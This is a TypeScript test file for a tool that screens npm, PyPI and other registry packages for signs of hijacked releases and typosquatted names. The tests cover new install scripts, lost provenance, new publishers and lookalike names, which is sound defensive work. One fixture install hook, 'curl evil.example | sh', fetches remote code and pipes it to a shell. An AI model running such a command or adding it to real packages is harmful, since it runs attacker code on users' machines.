import { describe, expect, it } from 'vitest';
import { releaseHistory, slimPackument } from '../src/adapters/npm.js';
import { ALL_CHECKS, CHECKS, DEFAULT_CHECKS } from '../src/check-list.js';
import { evaluate, verdictOf, wantsExtendedNames } from '../src/checks.js';
import { NPM_POPULAR } from '../src/data/npm-popular.js';
import { findLookalikeDetailed } from '../src/similarity.js';
import type { CheckId, PackageFacts, ReleaseFacts } from '../src/types.js';
import { daysAgo, facts, hoursAgo, NOW, packument, policy } from './helpers.js';

const at = (iso: string) => new Date(iso);
const run = (f: PackageFacts, opts: { enable?: CheckId[]; disable?: CheckId[]; strict?: boolean; relaxed?: boolean } = {}) => {
  const checks = new Set(DEFAULT_CHECKS);
  for (const id of opts.enable ?? []) checks.add(id);
  for (const id of opts.disable ?? []) checks.delete(id);
  const findings = evaluate(f, policy({ checks, strict: opts.strict ?? false, relaxed: opts.relaxed ?? false }), NOW, NPM_POPULAR);
  return { findings, verdict: verdictOf(findings, opts.strict ?? false), checks: findings.map((x) => `${x.check}:${x.severity}`) };
};
const release = (version: string, more: Partial<ReleaseFacts> = {}): ReleaseFacts => ({ version, installScripts: {}, ...more });

describe('check list', () => {
  it('has unique ids, a required existence check, and some checks off by default', () => {
    expect(new Set(CHECKS.map((c) => c.id)).size).toBe(CHECKS.length);
    expect(CHECKS.find((c) => c.id === 'existence')?.required).toBe(true);
    expect(DEFAULT_CHECKS.has('malware')).toBe(true);
    for (const off of ['vulnerabilities', 'size-jump', 'dependencies', 'hook-updates'] as const) expect(DEFAULT_CHECKS.has(off)).toBe(false);
    expect(ALL_CHECKS.size).toBe(CHECKS.length);
  });
});

describe('turning checks off', () => {
  it('drops the findings of a check that is off', () => {
    const lowUse = facts({ weeklyDownloads: 10 });
    expect(run(lowUse).checks).toContain('popularity:warn');
    expect(run(lowUse, { disable: ['popularity'] }).checks).not.toContain('popularity:warn');
  });

  it('keeps reporting a missing package whatever is turned off', () => {
    const r = run(facts({ exists: false }), { disable: [...ALL_CHECKS].filter((c) => c !== 'existence') });
    expect(r.verdict).toBe('block');
  });

  it('splits the version cooldown from the package age', () => {
    const fresh = facts({ versionPublishedAt: at(hoursAgo(5)) });
    expect(run(fresh).checks).toEqual(['cooldown:warn']);
    expect(run(fresh, { disable: ['cooldown'] }).checks).toEqual([]);
    // A brand-new package is the age check's; the cooldown says nothing more.
    const young = facts({ createdAt: at(daysAgo(2)), versionPublishedAt: at(hoursAgo(5)) });
    expect(run(young).checks).toEqual(['age:block']);
  });
});

describe('signs of a hijacked release', () => {
  it('blocks a version that adds an install script the version before did not have', () => {
    const f = facts({
      version: '2.0.1',
      installScripts: { postinstall: 'node setup.js' },
      previous: release('2.0.0'),
    });
    const r = run(f);
    expect(r.checks).toContain('new-install-script:block');
    expect(r.findings.find((x) => x.check === 'new-install-script')!.message).toContain('2.0.0 before it didn');
    expect(run(f, { relaxed: true }).checks).toContain('new-install-script:warn');
    expect(run(f, { disable: ['new-install-script'] }).checks).not.toContain('new-install-script:block');
  });

  it('blocks a new npm install hook even when the release before already had another script', () => {
    const f = facts({
      version: '2.0.1',
      installScripts: { postinstall: 'echo hi', preinstall: 'curl evil.example | sh' },
      previous: release('2.0.0', { installScripts: { postinstall: 'echo hi' } }),
    });
    const r = run(f);
    expect(r.checks.filter((c) => c.startsWith('new-install-script'))).toEqual(['new-install-script:block']);
    expect(r.findings.find((x) => x.check === 'new-install-script')!.message).toContain('preinstall: curl evil.example | sh');
  });

  it('leaves a changed script, a renamed hook and other registries alone when the release before had scripts', () => {
    const quiet = (now: Record<string, string>, was: Record<string, string>, ecosystem: 'npm' | 'crates' = 'npm') =>
      run(facts({ ecosystem, version: '2.0.1', installScripts: now, previous: release('2.0.0', { installScripts: was }) })).checks;
    expect(quiet({ postinstall: 'node setup.js --v2' }, { postinstall: 'node setup.js' })).not.toContain('new-install-script:block');
    expect(quiet({ postinstall: 'node  install.js' }, { install: 'node install.js' })).not.toContain('new-install-script:block');
    expect(quiet({ 'build script': 'build.rs', 'proc-macro': 'yes' }, { 'build script': 'build.rs' }, 'crates')).not.toContain('new-install-script:block');
  });

  it('only warns on PyPI, where wheels often come a little after the source release', () => {
    const f = facts({
      ecosystem: 'pypi',
      version: '1.1',
      installScripts: { 'source build': 'no wheel' },
      previous: release('1.0'),
    });
    expect(run(f).checks).toContain('new-install-script:warn');
  });

  it('warns when the release before had provenance and this one does not', () => {
    const f = facts({ version: '1.0.1', release: release('1.0.1', { provenance: false }), previous: release('1.0.0', { provenance: true }) });
    expect(run(f).checks).toEqual(['provenance:warn']);
    const both = facts({ version: '1.0.1', release: release('1.0.1', { provenance: true }), previous: release('1.0.0', { provenance: true }) });
    expect(run(both).checks).toEqual([]);
  });

  it('notes a new publisher, and blocks when it comes with another sign', () => {
    const f = facts({
      version: '1.0.1',
      releaseCount: 12,
      release: release('1.0.1', { publisher: 'newcomer', provenance: false }),
      publisherKnown: false,
      previous: release('1.0.0'),
    });
    expect(run(f).checks).toEqual(['new-publisher:info']);
    const hijack = { ...f, previous: release('1.0.0', { provenance: true }) };
    const r = run(hijack);
    expect(r.checks).toEqual(['provenance:warn', 'new-publisher:info', 'takeover:block']);
    expect(r.verdict).toBe('block');
  });

  it('notes a release after a long silence while it is recent', () => {
    const f = facts({ version: '3.0.0', versionPublishedAt: at(daysAgo(10)), lastReleaseBefore: at(daysAgo(900)) });
    expect(run(f).checks).toEqual(['dormant:info']);
    expect(run({ ...f, versionPublishedAt: at(daysAgo(200)), lastReleaseBefore: at(daysAgo(900)) }).checks).toEqual([]);
    expect(run({ ...f, lastReleaseBefore: at(daysAgo(100)) }).checks).toEqual([]);
  });

  it('flags huge version numbers, blocking them on packages with few releases', () => {
    const lone = facts({ name: 'acme-internal-utils', version: '99.0.0', releaseCount: 1 });
    expect(run(lone).checks).toEqual(['version-jump:block']);
    const jump = facts({ name: 'some-lib', version: '900.0.0', releaseCount: 40, previous: release('1.2.3') });
    expect(run(jump).checks).toEqual(['version-jump:warn']);
    // Packages with big real version numbers count up to them.
    expect(run(facts({ version: '128.0.1', previous: release('127.0.0'), releaseCount: 300 })).checks).toEqual([]);
    expect(run(facts({ version: '99.0.0', releaseCount: 1, knownPopular: 'listed' })).checks).toEqual([]);
    // Calendar versions, and lookups without a release history (Maven), are left alone.
    expect(run(facts({ version: '2026.6', releaseCount: 1 })).checks).toEqual([]);
    expect(run(facts({ ecosystem: 'maven', name: 'org.json:json', version: '20260814' })).checks).toEqual([]);
    expect(run(facts({ version: '20260814.0.0', previous: release('1.0.0'), releaseCount: 9 })).checks).toEqual([]);
  });

  it('flags a release ten times bigger than the one before, only when turned on', () => {
    const f = facts({ version: '1.0.1', release: release('1.0.1', { size: 40_000_000 }), previous: release('1.0.0', { size: 300_000 }) });
    expect(run(f).checks).toEqual([]);
    expect(run(f, { enable: ['size-jump'] }).checks).toEqual(['size-jump:warn']);
    const small = facts({ version: '1.0.1', release: release('1.0.1', { size: 900_000 }), previous: release('1.0.0', { size: 50_000 }) });
    expect(run(small, { enable: ['size-jump'] }).checks).toEqual([]);
  });
});

describe('npm release history', () => {
  const doc = slimPackument(
    packument({
      name: 'demo',
      created: daysAgo(1000),
      versions: [
        { v: '1.0.0', at: daysAgo(1000), publisher: 'alice', provenance: true, size: 1000, dependencies: { a: '^1' } },
        { v: '1.1.0', at: daysAgo(900), publisher: 'alice', provenance: true, size: 1100, dependencies: { a: '^1' } },
        { v: '2.0.0-beta.1', at: daysAgo(20), publisher: 'alice' },
        { v: '1.1.1', at: daysAgo(10), publisher: 'mallory', scripts: { postinstall: 'node x.js' }, dependencies: { a: '^1', b: '^2' } },
      ],
    }),
  );

  it('keeps the publisher, provenance, size and dependencies of each version', () => {
    expect(doc.versions?.['1.0.0']).toMatchObject({ publisher: 'alice', provenance: true, size: 1000, deps: { a: '^1' } });
  });

  it('does not count an empty attestations object as signed provenance', () => {
    const raw = packument({ name: 'x', versions: [{ v: '1.0.0', at: daysAgo(10) }] });
    raw.versions!['1.0.0']!.dist = { attestations: {} };
    expect(slimPackument(raw).versions?.['1.0.0']?.provenance).toBeUndefined();
  });

  it('compares a stable release with the stable one before it', () => {
    const h = releaseHistory(doc, '1.1.1');
    expect(h.previous?.version).toBe('1.1.0');
    expect(h.previous?.provenance).toBe(true);
    expect(h.release).toMatchObject({ version: '1.1.1', publisher: 'mallory', provenance: false, dependencies: { a: '^1', b: '^2' } });
    expect(h.release?.installScripts).toEqual({ postinstall: 'node x.js' });
    expect(h.publisherKnown).toBe(false);
    expect(h.lastReleaseBefore?.toISOString()).toBe(daysAgo(20));
    expect(h.releaseCount).toBe(4);
  });

  it('blocks this pattern end to end: new install script, lost provenance and a new publisher', () => {
    const f = facts({ version: '1.1.1', installScripts: { postinstall: 'node x.js' }, ...releaseHistory(doc, '1.1.1') });
    const r = run(f);
    expect(r.verdict).toBe('block');
    expect(r.checks).toEqual(expect.arrayContaining(['new-install-script:block', 'provenance:warn', 'new-publisher:info', 'takeover:block']));
  });
});

describe('lookalike names', () => {
  const popular = new Set(['lodash', 'moment', 'cross-env', 'express', 'requests', '@babel/core', '@typescript-eslint/parser', 'node-fetch']);
  const extended = new Set(['left-pad', 'colors', 'colord', 'safe-buffer', 'safer-buffer']);
  const find = (name: string, eco = 'npm') => findLookalikeDetailed(name, popular, extended, eco);

  it('finds typos and separator games against the curated list', () => {
    expect(find('lodahs')).toMatchObject({ target: 'lodash', how: 'typo', strong: true });
    expect(find('crossenv')).toMatchObject({ target: 'cross-env', how: 'same-letters', strong: true });
  });

  it('finds look-alike characters', () => {
    // rn for m: two edits, too many for a six-letter name, but it reads the same.
    expect(find('rnoment')).toMatchObject({ target: 'moment', how: 'look-alike', strong: true });
    expect(find('l0dash')).toMatchObject({ target: 'lodash', strong: true });
  });

  it('finds reordered words, added words and dropped scopes', () => {
    expect(find('env-cross')).toMatchObject({ target: 'cross-env', how: 'reordered', strong: false });
    expect(find('lodash-utils')).toMatchObject({ target: 'lodash', how: 'added-word', extra: '-utils' });
    expect(find('node-fetch-js')).toMatchObject({ target: 'node-fetch', how: 'added-word' });
    expect(find('py-requests', 'pypi')).toMatchObject({ target: 'requests', extra: 'py-' });
    expect(find('typescripteslintparser')).toMatchObject({ target: '@typescript-eslint/parser', how: 'scope' });
    expect(find('babelcore')).toMatchObject({ target: '@babel/core' });
  });

  it('matches the long list only strictly, and never flags names on either list', () => {
    expect(find('left-padd')).toMatchObject({ target: 'left-pad', how: 'typo', strong: false });
    expect(find('colord')).toBeUndefined();
    expect(find('safer-buffer')).toBeUndefined();
    expect(find('lodash')).toBeUndefined();
    expect(find('chalk-animation-studio')).toBeUndefined();
  });

  it('blocks a little-used, fairly new combosquat and only warns about an old one', () => {
    const base = { name: 'lodash-utils', weeklyDownloads: 20 };
    expect(run(facts({ ...base, createdAt: at(daysAgo(60)) })).checks).toContain('name-similarity:block');
    expect(run(facts({ ...base, createdAt: at(daysAgo(2000)) })).checks).toContain('name-similarity:warn');
    expect(run(facts({ ...base, weeklyDownloads: 50_000 })).checks).not.toContain('name-similarity:warn');
  });

  it('suggests the real name for a missing combosquat', () => {
    const r = run(facts({ name: 'lodash-utils', exists: false }));
    expect(r.findings[0]!.message).toContain('Did you mean "lodash"?');
  });

  it('loads the long list only when it could matter', () => {
    const p = policy();
    expect(wantsExtendedNames(facts({ weeklyDownloads: 50 }), p, NPM_POPULAR)).toBe(true);
    expect(wantsExtendedNames(facts({ exists: false }), p, NPM_POPULAR)).toBe(true);
    expect(wantsExtendedNames(facts({ weeklyDownloads: 5_000_000 }), p, NPM_POPULAR)).toBe(false);
    expect(wantsExtendedNames(facts({ name: 'react', weeklyDownloads: 5 }), p, NPM_POPULAR)).toBe(false);
  });
});

describe('speed of lookalike matching against the long lists', () => {
  it('stays fast: the long list is matched only for little-used packages, so this bounds the worst case', async () => {
    const { npmExtended } = await import('../src/data/npm-extended.js');
    const { pypiExtended } = await import('../src/data/pypi-extended.js');
    const started = performance.now();
    const npm = npmExtended();
    findLookalikeDetailed('my-cool-unknown-lib', NPM_POPULAR, npm, 'npm');
    const first = performance.now() - started;
    const again = performance.now();
    for (const name of ['lodahs', 'reacct-dom', 'axios-utils', 'node-fetch-js', 'super-long-package-name-here-xyz', 'vue-router-next-pro']) {
      findLookalikeDetailed(name, NPM_POPULAR, npm, 'npm');
    }
    findLookalikeDetailed('reqeusts-toolbelt-pro', new Set(['requests']), pypiExtended(), 'pypi');
    const more = performance.now() - again;
    // ~45 ms and ~15 ms on a laptop; the limits leave room for slow CI machines.
    expect(first).toBeLessThan(600);
    expect(more).toBeLessThan(400);
  });
});
